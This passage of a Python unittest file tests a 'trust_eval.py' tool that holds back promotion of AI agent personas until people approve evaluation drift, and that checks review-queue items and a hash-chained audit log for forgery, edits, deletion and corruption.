        with mock.patch("sys.argv", ["trust_eval.py", "promotion", "patricia", "--state-dir", str(self.tmp / "runs"),
                                     "--approvers", str(self.tmp / "their-keys")]), \
                mock.patch.object(te, "promotion", return_value=["held"]) as asked, \
                contextlib.redirect_stderr(io.StringIO()):
            te.main()
        self.assertEqual(asked.call_args.args[1].approvers, self.tmp / "their-keys")

    def test_an_unsigned_denial_of_verified_drift_still_holds(self):
        self.named(identity="verified")
        self.engine.approvers = self.tmp / "approvers"
        self.engine.approvers.write_text(keys.line(APPROVER, "one"))
        result = self.drift()[0]
        plain = self.engine.drift(te.agent(PATRICIA), result, {})["id"]
        self.engine.answer_item(plain, "denied", by=APPROVER, reason="no")
        self.assertIn("was denied", self.held()[0])

    def test_an_item_that_cant_be_read_holds_and_doesnt_crash(self):
        _, item = self.drift()
        self.engine.answer_item(item, "approved")
        good = self.engine.item(item)
        for change in ({"source": ["x"]}, {"source": None}, {"answer": ["denied"]}, {"answer": "denied"}):
            with self.subTest(change=change):
                self.path("sha256:" + "f" * 64).write_text(json.dumps(dict(good, id="sha256:" + "f" * 64, **change)))
                self.assertEqual(len(self.held()), 1)
                self.assertIn("can't be read", self.held()[0])

    def test_a_not_run_approval_comes_from_a_named_approver_too(self):
        items = [self.not_run() for _ in range(te.NOT_RUN_LIMIT)]
        for _, [item] in items[1:]:
            self.engine.answer_item(item["id"], "approved")
        entry, [first] = items[0]
        self.refuses(first["id"])
        plain = self.engine.drift(te.agent(PATRICIA), entry["id"], {}, "not-run")["id"]
        self.engine.answer_item(plain, "approved", by="usr_other")
        self.assertIn(f"{plain} was approved by usr_other", self.held()[0])
        self.answered_again(entry["id"], "not-run")

    def test_a_queue_item_whose_id_isnt_text_holds_and_doesnt_crash(self):
        _, item = self.drift()
        self.engine.answer_item(item, "approved")
        self.assertEqual(self.held(), [])
        for bad in ([item], {"id": item}, None, 7):
            with self.subTest(bad=bad):
                self.path("sha256:" + "f" * 64).write_text(json.dumps(dict(self.engine.item(item), id=bad)))
                self.assertEqual(len(self.held()), 1)
                self.assertIn("its ID isn't the one its file is named for", self.held()[0])
                with mock.patch.object(te.engine.check_audit, "misnamed", lambda *a: None):  # given one, it holds too
                    self.assertEqual(len(self.held()), 1)
                    self.assertIn("1 queue item(s) have an id that isn't text", self.held()[0])

    def test_no_drift_needs_no_log(self):
        self.assertFalse(self.engine.audit_path.exists())
        self.assertEqual(self.held(), [])

    def test_an_approval_only_the_queue_shows_holds_until_asked_again_and_answered(self):
        result, item = self.drift()
        self.forge(item)
        self.assertIn("no approval the audit log backs", self.held()[0])
        self.answered_again(result)

    def test_an_approval_that_differs_from_the_logs_doesnt_count(self):
        for change in ({"by": "usr_other"}, {"via": "mcp"}):
            with self.subTest(change=change):
                _, item = self.drift()
                self.engine.answer_item(item, "approved")
                self.assertEqual(self.held(), [])
                saved = self.path(item).read_text()
                self.edit(item, lambda i: i["answer"].update(change))
                self.assertIn("no approval the audit log backs", self.held()[0])
                self.path(item).write_text(saved)

    def test_an_edited_item_holds_until_asked_again(self):
        for change in (lambda i: i["present"].update(summary="all is well"),
                       lambda i: i["source"].update(finding="cost"),
                       lambda i: i["source"].update(passport="barry"),
                       lambda i: i.update(kind="team")):
            with self.subTest():
                result, item = self.drift()
                self.engine.answer_item(item, "approved")
                self.edit(item, change)
                self.assertEqual(len(self.held()), 1)
                self.assertIn("was edited after it was written", self.held()[0])
                self.answered_again(result)

    def test_a_deleted_item_holds_until_asked_again_answered_or_not(self):
        for answer in (False, True):
            with self.subTest(answer=answer):
                result, item = self.drift()
                if answer:
                    self.engine.answer_item(item, "approved")
                self.path(item).unlink()
                self.assertEqual(self.held(), [f"drift {item} is missing from the queue; ask about it again with "
                                               f"trust_eval.py ask-again {result}"])
                self.answered_again(result)

    def test_an_item_that_was_never_written_holds_until_asked_again(self):
        """The log's entry comes before the item, and the result before both."""
        for broken, message in (("write", "is missing from the queue"), ("append_audit", "has no item the audit log names")):
            with self.subTest(broken=broken):
                with mock.patch.object(self.engine, broken, side_effect=OSError("disk full")), self.assertRaises(OSError):
                    self.drift()
                self.assertIn(message, self.held()[0])
                self.answered_again(list(te.vp.read_results(self.results))[-1])

    def test_ask_again_can_be_run_again_after_a_failed_write(self):
        result, item = self.drift()
        self.path(item).unlink()
        with mock.patch.object(self.engine, "write", side_effect=OSError("disk full")), self.assertRaises(OSError):
            te.ask_again(self.engine, result)
        self.assertEqual(len(self.held()), 1)
        self.answered_again(result)

    def test_an_archived_log_holds_what_it_answered_until_asked_again(self):
        result, item = self.drift()
        self.engine.answer_item(item, "approved")
        self.archive()
        self.assertIn("has no item the audit log names", self.held()[0])
        self.answered_again(result)

    def test_an_archived_log_with_its_item_missing_too_holds_until_asked_again(self):
        result, item = self.drift()
        self.engine.answer_item(item, "approved")
        self.archive()
        self.path(item).unlink()
        self.assertIn("has no item the audit log names", self.held()[0])
        self.answered_again(result)

    def test_an_open_item_from_an_archived_log_is_asked_again_and_replaced(self):
        result, item = self.drift()
        self.archive()
        self.assertIn("no answer to it counts", self.held()[0])
        self.answered_again(result)
        self.assertEqual(self.engine.item(item)["status"], "expired")

    def test_asking_again_replaces_the_open_item_and_the_newest_decides(self):
        result, old = self.drift()
        new = te.ask_again(self.engine, result)["id"]
        self.assertNotEqual(old, new)
        self.assertEqual(self.engine.item(old)["status"], "expired")
        with self.assertRaisesRegex(te.engine.EngineError, "is expired; only an open item can be answered"):
            self.engine.answer_item(old, "approved")
        self.assertEqual(self.held(), [f"drift {new} holds promotion until a person answers it"])
        self.edit(old, lambda i: i.update(status="open"))  # as when closing it failed
        self.engine.answer_item(old, "approved")
        self.assertEqual(self.held(), [f"drift {new} holds promotion until a person answers it"])
        self.engine.answer_item(new, "approved")
        self.assertEqual(self.held(), [])

    def test_a_new_item_shows_what_the_first_did_and_names_who_was_evaluated(self):
        result, old = self.drift()
        self.edit(old, lambda i: i.update(present={}))
        new = te.ask_again(self.engine, result)
        entry = te.vp.read_results(self.results)[result]
        self.assertEqual(new["present"], te.presentation(PATRICIA, entry))
        self.assertEqual((new["agent"], new["source"]["result"]), (te.agent(PATRICIA), result))
        self.assertEqual(audit.check(self.engine.audit_path), [])

    def test_a_denial_survives_asking_again_a_reset_status_and_a_missing_item(self):
        result, item = self.drift()
        self.engine.answer_item(item, "denied", reason="hold until the model is fixed")
        self.assertIn("was denied (hold until the model is fixed)", self.held()[0])
        self.refused("was denied", result)
        self.edit(item, lambda i: i.update(status="open", answer=None))
        self.assertIn("was denied (the audit log has the denial)", self.held()[0])
        self.engine.answer_item(item, "approved")
        self.assertIn("was denied", self.held()[0])
        self.path(item).unlink()
        self.assertIn("was denied", self.held()[0])
        self.refused("was denied", result)

    def test_a_denial_only_the_queue_shows_counts_even_with_the_log_archived(self):
        result, item = self.drift()
        self.engine.answer_item(item, "denied", reason="not yet")
        self.archive()
        self.assertIn("was denied (not yet)", self.held()[0])
        self.refused("was denied", result)

    def test_a_denial_of_a_replaced_item_counts(self):
        result, old = self.drift()
        te.ask_again(self.engine, result)
        self.edit(old, lambda i: i.update(status="open"))
        self.engine.answer_item(old, "denied", reason="no")
        self.assertIn("was denied", self.held()[0])

    def test_an_old_logs_denial_whose_item_is_gone_holds_all_the_agents_drift(self):
        result, item = self.drift()
        self.engine.answer_item(item, "denied", reason="no")
        self.strip()
        self.assertEqual(len(self.held()), 1, "the item still says which result it is about")
        self.path(item).unlink()
        self.assertTrue(any(f"a denial of drift {item}, whose item is gone" in h for h in self.held()))
        self.engine.clock = lambda: AT
        self.engine.answer_item(te.ask_again(self.engine, result)["id"], "approved")
        self.assertEqual(len(self.held()), 1, "an approval of another item doesn't undo it")
        newer = dict(self.current(), at="2099-01-01T00:00:00Z")
        with mock.patch.object(te, "baseline", lambda p: newer):
            self.assertEqual(self.held(), [])

    def test_an_old_logs_approval_still_counts_while_its_item_is_intact(self):
        _, item = self.drift()
        self.engine.answer_item(item, "approved")
        self.strip()
        self.assertEqual(self.held(), [])

    def test_an_edited_item_the_log_cant_match_is_moved_out_and_opens_nothing(self):
        result, item = self.drift()
        self.strip()
        self.edit(item, lambda i: i["source"].update(result="another"))
        self.assertTrue(any("a person moves it out of the queue" in h for h in self.held()))
        self.path(item).unlink()
        self.assertEqual(len(self.held()), 1)
        self.answered_again(result)

    def test_another_agents_denial_holds_only_that_agent(self):
        barry = te.agent(te.passport("barry"))
        item = self.engine.drift(barry, "2030-01-15-barry-eval", {})
        self.engine.answer_item(item["id"], "denied", reason="no")
        self.path(item["id"]).unlink()
        self.assertEqual(self.held(), [])
        self.assertEqual(len(te.promotion("barry", self.engine)), 1)

    def test_an_answer_entry_that_names_no_agent_is_anothers_when_its_item_is(self):
        barry = te.agent(te.passport("barry"))
        item = self.engine.drift(barry, "2030-01-15-barry-eval", {})
        denial = {"kind": "drift.answered", "item": item["id"], "decision": "denied", "by": APPROVER, "via": "cli"}
        self.engine.append_audit(denial)
        self.assertEqual(self.held(), [])
        gone = dict(denial, item="sha256:" + "e" * 64)
        self.engine.append_audit(dict(gone, agent=barry))  # an item no entry left names, but whose agent is told
        self.assertEqual(self.held(), [])
        self.engine.append_audit(gone)  # neither says whose it is, so it may be hers
        self.assertEqual(len(self.held()), 1)

    def test_another_agents_item_never_answers_for_hers(self):
        result, _ = self.drift()
        barry = te.agent(te.passport("barry"))
        theirs = self.engine.drift(barry, result, {})
        self.engine.answer_item(theirs["id"], "approved")
        self.engine.append_audit({"kind": "drift", "agent": te.agent(PATRICIA), "item": theirs["id"], "result": result,
                                  "finding": "drift"})
        self.assertEqual(len(self.held()), 1)

    def test_a_log_whose_entries_dont_fit_the_format_holds_and_isnt_read(self):
        entry = {"seq": 1, "at": "2030-01-15T09:00:00Z", "prev": audit.GENESIS, "kind": "drift"}  # no agent, no item
        self.engine.audit_path.write_text(json.dumps(dict(entry, hash=audit.entry_hash(entry))) + "\n")
        self.assertEqual(len(self.held()), 1)
        self.assertIn("the audit log fails its check", self.held()[0])

    def test_a_log_that_fails_its_check_holds_even_with_an_empty_queue(self):
        result, item = self.drift()
        self.engine.answer_item(item, "approved")
        good = self.engine.audit_path.read_text()
        for bad in (good.replace(APPROVER, "usr_other"), good[:-5], "\xff not a log\n"):
            with self.subTest(bad=bad[-20:]):
                self.engine.audit_path.write_text(bad)
                self.assertTrue(any("the audit log fails its check" in h for h in self.held()))
                self.refused("the audit log fails its check", result)
        self.engine.audit_path.write_bytes(b"\xff\xfe\n")
        self.path(item).unlink()
        self.results.write_text("")
        with mock.patch.object(te, "results_file", lambda p: Path(te.HIVE / "deploy/azure/eval/results.jsonl")):
            self.assertEqual(len(self.held()), 1)
            self.assertIn("can't be read", self.held()[0])

    def test_drift_from_before_the_baseline_holds_nothing_and_isnt_asked_about(self):
        entry, _ = self.record([run(miss=["local-typo"]), run(miss=["local-typo"])])
        self.path(self.engine.items()[0]["id"]).unlink()
        self.archive()
        newer = dict(self.current(), at="2030-02-01T00:00:00Z")
        with mock.patch.object(te, "baseline", lambda p: newer):
            self.assertEqual(self.held(), [])
            self.refused("is from before the current baseline", entry["id"])

    def test_a_day_with_no_time_counts_as_after_a_baseline_that_day(self):
        self.assertTrue(te.recorded_since("2026-12-14", "2026-12-14T20:03:11Z"))
        self.assertTrue(te.recorded_since("2026-12-14T00:00:00Z", "2026-12-14"))
        self.assertFalse(te.recorded_since("2026-12-14T21:00:00+02:00", "2026-12-14T20:03:11Z"))
        self.assertFalse(te.recorded_since("2026-12-13", "2026-12-14"))
        for unreadable in (None, "", "soon", 20261214):
            self.assertTrue(te.recorded_since(unreadable, "2026-12-14"), "one that can't be read holds")

    def test_a_results_line_that_may_hide_drift_holds(self):
        result, item = self.drift()
        self.engine.answer_item(item, "approved")
        good = self.results.read_text()
        entry = te.vp.read_results(self.results)[result]
        other = copy.deepcopy(entry)
        other["eval"].update(passport="barry", findings="drift")
        for line, why in (("{not json", "can't be read as a result"), ("[]", "can't be read as a result"),
                          ('{"at": "2030-01-15"}', "can't be read as a result"),
                          (json.dumps(dict(entry, eval=dict(entry["eval"], findings=[]))), f"records {result} again"),
                          (json.dumps(dict(entry, id="x", eval=dict(entry["eval"], findings="drift"))), "findings that can't be read"),
                          (json.dumps(dict(entry, id="x", eval=dict(entry["eval"], findings=["Drift"]))), "findings that can't be read"),
                          (json.dumps(dict(entry, id="x", eval=None)), "findings that can't be read")):
            with self.subTest(line=line[:30]):
                self.results.write_text(good + line + "\n")
                self.assertEqual(len(self.held()), 1)
                self.assertIn(why, self.held()[0])
                self.refused(why, result)
        self.results.write_text(good + "\n" + json.dumps(dict(other, id="x")) + "\n")
        self.assertEqual(self.held(), [], "a blank line, and another agent's findings, are nothing of hers")
        self.results.write_bytes(good.encode() + b"\xff\n")
        self.assertIn("so what its evaluations found isn't known", self.held()[0])

    def test_a_result_the_file_lost_still_holds_by_its_item_or_the_log(self):
        shutil.copy(self.results, self.tmp / "before.jsonl")
        result, item = self.drift()
        shutil.copy(self.tmp / "before.jsonl", self.results)
        self.assertEqual(len(self.held()), 1)
        new = te.ask_again(self.engine, result)  # shown what the intact item showed
        self.assertEqual(new["present"], json.loads(self.path(item).read_text())["present"])
        for i in (item, new["id"]):
            self.path(i).unlink()
        self.assertIn("is missing from the queue", self.held()[0])
        self.refused("nothing to show a person: restore either from a copy", result)

    def test_a_hosted_file_is_checked_with_its_own_queue_and_not_run_counts_across_both(self):
        hosted = self.tmp / "hosted.jsonl"
        self.drift()  # the repo's, sent to the local queue
        shared = te.engine.Engine(self.tmp / "share" / "runs", log=lambda *a: None, actor=APPROVER)
        self.assertEqual(te.promotion("patricia", shared, [hosted]), [], "the local call checks the repo's")
        self.assertEqual(len(te.promotion("patricia", shared)), 1)
        entry = te.result(PATRICIA, SUITE, [run(miss=["local-typo"])] * 2, AT, "review-a", None, None, hosted, "weekly-eval")
        [item] = te.record(shared, PATRICIA, entry, hosted)
        shared.item_path(item["id"]).unlink()
        self.assertIn("is missing from the queue", te.promotion("patricia", shared, [hosted])[0])
        with self.assertRaisesRegex(te.EvalError, "no evaluation"):
            te.ask_again(te.engine.Engine(self.tmp / "x" / "runs", log=lambda *a: None), entry["id"])
        shared.answer_item(te.ask_again(shared, entry["id"], results=[hosted])["id"], "approved")
        self.assertEqual(te.promotion("patricia", shared, [hosted]), [])

    def test_not_run_evaluations_count_across_the_repo_and_the_share(self):
        hosted = self.tmp / "hosted.jsonl"
        for _ in range(te.NOT_RUN_LIMIT - 1):
            self.not_run()
        self.assertEqual(self.held(), [])
        out = [dict(o, errored=o["id"] == "local-typo") for o in outcomes()]
        entry = te.result(PATRICIA, SUITE, [te.run_record(SUITE, out)], AT, "review-a", None, None, hosted, "weekly-eval")
        te.record(self.engine, PATRICIA, entry, hosted)
        self.assertEqual(len(self.held(hosted)), 1)

    def test_a_not_run_approval_follows_the_same_rules(self):
        items = [self.not_run() for _ in range(te.NOT_RUN_LIMIT)]
        for _, [item] in items[1:]:
            self.engine.answer_item(item["id"], "approved")
        entry, [first] = items[0]
        self.forge(first["id"])
        self.assertEqual(len(self.held()), 1)
        self.assertIn(f"ask-again {entry['id']} --finding not-run", self.held()[0])
        self.path(first["id"]).unlink()
        self.assertIn("is missing from the queue", self.held()[0])
        self.answered_again(entry["id"], "not-run")

    def test_a_denied_not_run_stays_denied_until_an_evaluation_answers(self):
        items = [self.not_run() for _ in range(te.NOT_RUN_LIMIT)]
        for _, [item] in items[1:]:
            self.engine.answer_item(item["id"], "approved")
        entry, [first] = items[0]
        self.engine.answer_item(first["id"], "denied", reason="still failing")
        self.refused("was denied", entry["id"], "not-run")
        self.strip()
        self.path(first["id"]).unlink()
        # The log's entries are from today, so the evaluations must be from before them.
        self.results.write_text(self.results.read_text().replace("2030-01-15T09:00:00Z", "2026-12-15T09:00:00Z"))
        self.assertIn("a denial of", self.held()[0])
        self.engine.answer_item(te.ask_again(self.engine, entry["id"], "not-run")["id"], "approved")
        self.assertEqual(len(self.held()), 1, "an old log's denial still counts")
        self.record([run()])
        self.assertEqual(self.held(), [])

    def test_ask_again_refuses_what_holds_nothing(self):
        result, item = self.drift()
        self.refused("no evaluation nothing", "nothing")
        self.refused("found no not-run", result, "not-run")
        self.refused("only drift and not-run are asked about again", result, "cost")
        self.engine.answer_item(item, "approved")
        self.refused("is approved already", result)
        (self.engine.queue_dir / "bad.json").write_text("{")
        self.refused("queue file bad.json can't be read", result)

    def test_the_command_uses_the_log_beside_the_queue_it_is_given(self):
        result, item = self.drift()
        self.path(item).unlink()

        def command(*args):
            out = io.StringIO()
            with mock.patch("sys.argv", ["trust_eval.py", *args, "--state-dir", str(self.tmp / "elsewhere" / "runs"),
                                         "--queue-dir", str(self.engine.queue_dir)]), \
                    contextlib.redirect_stdout(out), contextlib.redirect_stderr(out):
                return te.main(), out.getvalue()
        code, out = command("promotion", "patricia")
        self.assertEqual((code, "is missing from the queue" in out), (1, True))
        code, out = command("ask-again", result)
        self.assertEqual((code, len(self.entries("drift"))), (0, 2))
        self.engine.answer_item(self.engine.items()[0]["id"], "approved")
        self.assertEqual(command("promotion", "patricia")[0], 0)
        with self.assertRaisesRegex(SystemExit, "refused: .*approved already"):
            command("ask-again", result)


LESSON = """---
name: no-group-blast-without-organizer
description: A message to a whole group needs the organizer's say-so, even when everyone opted in.
type: constraint
updated: 2026-12-02
source: review item sha256:%s
---

A message sent to a whole group needs the organizer's approval, even when every recipient
opted in to notifications.

**Why:** a person denied such a send, which the reviewer had allowed.
**How to apply:** block a group send that doesn't show the organizer's approval.
""" % ("ab" * 32)


class Lessons(Recorded):
    """A lesson is pinned, so it changes the pins, and a model swap keeps it only through the eval."""

    def setUp(self):
        super().setUp()
        lessons = HIVE / "lessons" / "patricia"
        if not lessons.is_dir():
            lessons.mkdir(parents=True)
            self.addCleanup(lessons.rmdir)
        lesson = lessons / "no-group-blast-without-organizer.md"
        lesson.write_text(LESSON)
        self.addCleanup(lesson.unlink, missing_ok=True)
        self.case = next(c["id"] for c in SUITE if not c.get("critical"))
        self.p = copy.deepcopy(PATRICIA)
        self.p["pins"]["lessons"] = [{"path": str(lesson.relative_to(REPO_ROOT)),
                                      "sha256": te.vp.file_sha256(lesson), "cases": [self.case]}]

    def promotion(self, p, entry):
        """te.promotion for p as Patricia's passport, with entry as its baseline."""
        p = copy.deepcopy(p)
        p["eval"]["baseline"].update(met=entry["eval"]["runs"][0]["met"],
                                     result=p["eval"]["baseline"]["result"].split("#")[0] + "#" + entry["id"])
        (self.tmp / "passports" / "patricia").mkdir(parents=True, exist_ok=True)
        (self.tmp / "passports" / "patricia" / "passport.json").write_text(json.dumps(p))
        real = te.vp.baseline_result
        with mock.patch.object(te, "HIVE", self.tmp), \
                mock.patch.object(te.vp, "baseline_result", lambda ref: entry if ref.endswith(entry["id"]) else real(ref)):
            return te.promotion("patricia", self.engine)

    def test_a_lesson_changes_the_pins_so_it_needs_a_new_baseline(self):
        self.assertNotEqual(te.pins_digest(self.p), te.pins_digest(PATRICIA))
        self.assertIn("was recorded against other pins", te.holds(self.p, te.baseline(PATRICIA), [])[0])
        taught = te.result(self.p, SUITE, [run()], AT, "review-a", path=self.results)
        self.assertEqual(self.promotion(self.p, taught), [])

    def test_a_model_swap_is_held_until_its_eval_meets_the_lessons_cases(self):
        taught = te.result(self.p, SUITE, [run()], AT, "review-a", path=self.results)
        swapped = copy.deepcopy(self.p)
        swapped["pins"]["model"] = {"publisher": "anthropic", "name": "claude-opus-5-5", "version": "1"}
        held = self.promotion(swapped, taught)
        self.assertEqual(len(held), 1)
        self.assertIn("was recorded against other pins", held[0])
        missed = te.result(swapped, SUITE, [run(miss=[self.case])], AT, "review-a", path=self.results)
        self.assertEqual(self.promotion(swapped, missed),
                         [f"passport patricia is invalid: pins.lessons[0]: its baseline missed '{self.case}', a case "
                          "that tests the lesson; an agent's baseline must meet every case its lessons came from"])
        met = te.result(swapped, SUITE, [run()], AT, "review-a", path=self.results)
        self.assertEqual(self.promotion(swapped, met), [])

    def test_a_configuration_runs_the_lessons_after_the_prompt_files(self):
        pinned = te.vp.prompt_files(self.p)
        te.check_config(self.p, "patricia", "governance-review", pinned)
        with self.assertRaisesRegex(te.EvalError, "prompt files"):
            te.check_config(self.p, "patricia", "governance-review", pinned[:-1])

    def test_the_deployed_config_loads_the_lessons_after_the_prompt_files(self):
        render = load(HIVE / "deploy" / "azure" / "render_config.py", "render_config")
        root = self.tmp / "image"
        for rel in te.vp.prompt_files(self.p):
            (root / rel).parent.mkdir(parents=True, exist_ok=True)
            shutil.copy(REPO_ROOT / rel, root / rel)
        (root / "hives/agents-hive/passports/patricia").mkdir(parents=True)
        (root / "hives/agents-hive/passports/patricia/passport.json").write_text(json.dumps(self.p))
        self.assertEqual(render.pinned_prompts(root), te.vp.prompt_files(self.p))
        (root / self.p["pins"]["lessons"][0]["path"]).write_text(LESSON + "\nAnd one more thing.\n")
        with self.assertRaisesRegex(SystemExit, "isn't the version the passport pins"):
            render.pinned_prompts(root)

class Configuration(unittest.TestCase):
    PINNED = [f["path"] for f in PATRICIA["pins"]["prompt"]]

    def test_a_configuration_that_runs_the_pins_is_accepted(self):
        te.check_config(PATRICIA, "patricia", "governance-review", self.PINNED)

    def test_one_that_runs_other_prompt_files_or_another_contract_is_refused(self):
        for persona, capability, files, text in (
                ("patricia", "governance-review", self.PINNED[::-1], "prompt files"),
                ("patricia", "governance-review", self.PINNED[:2], "prompt files"),
                ("patricia", "orchestration", self.PINNED, "runs orchestration"),
                ("barry", "governance-review", self.PINNED, "for barry")):
            with self.subTest(text=text, files=files):
                with self.assertRaisesRegex(te.EvalError, text):
                    te.check_config(PATRICIA, persona, capability, files)


if __name__ == "__main__":
    unittest.main()
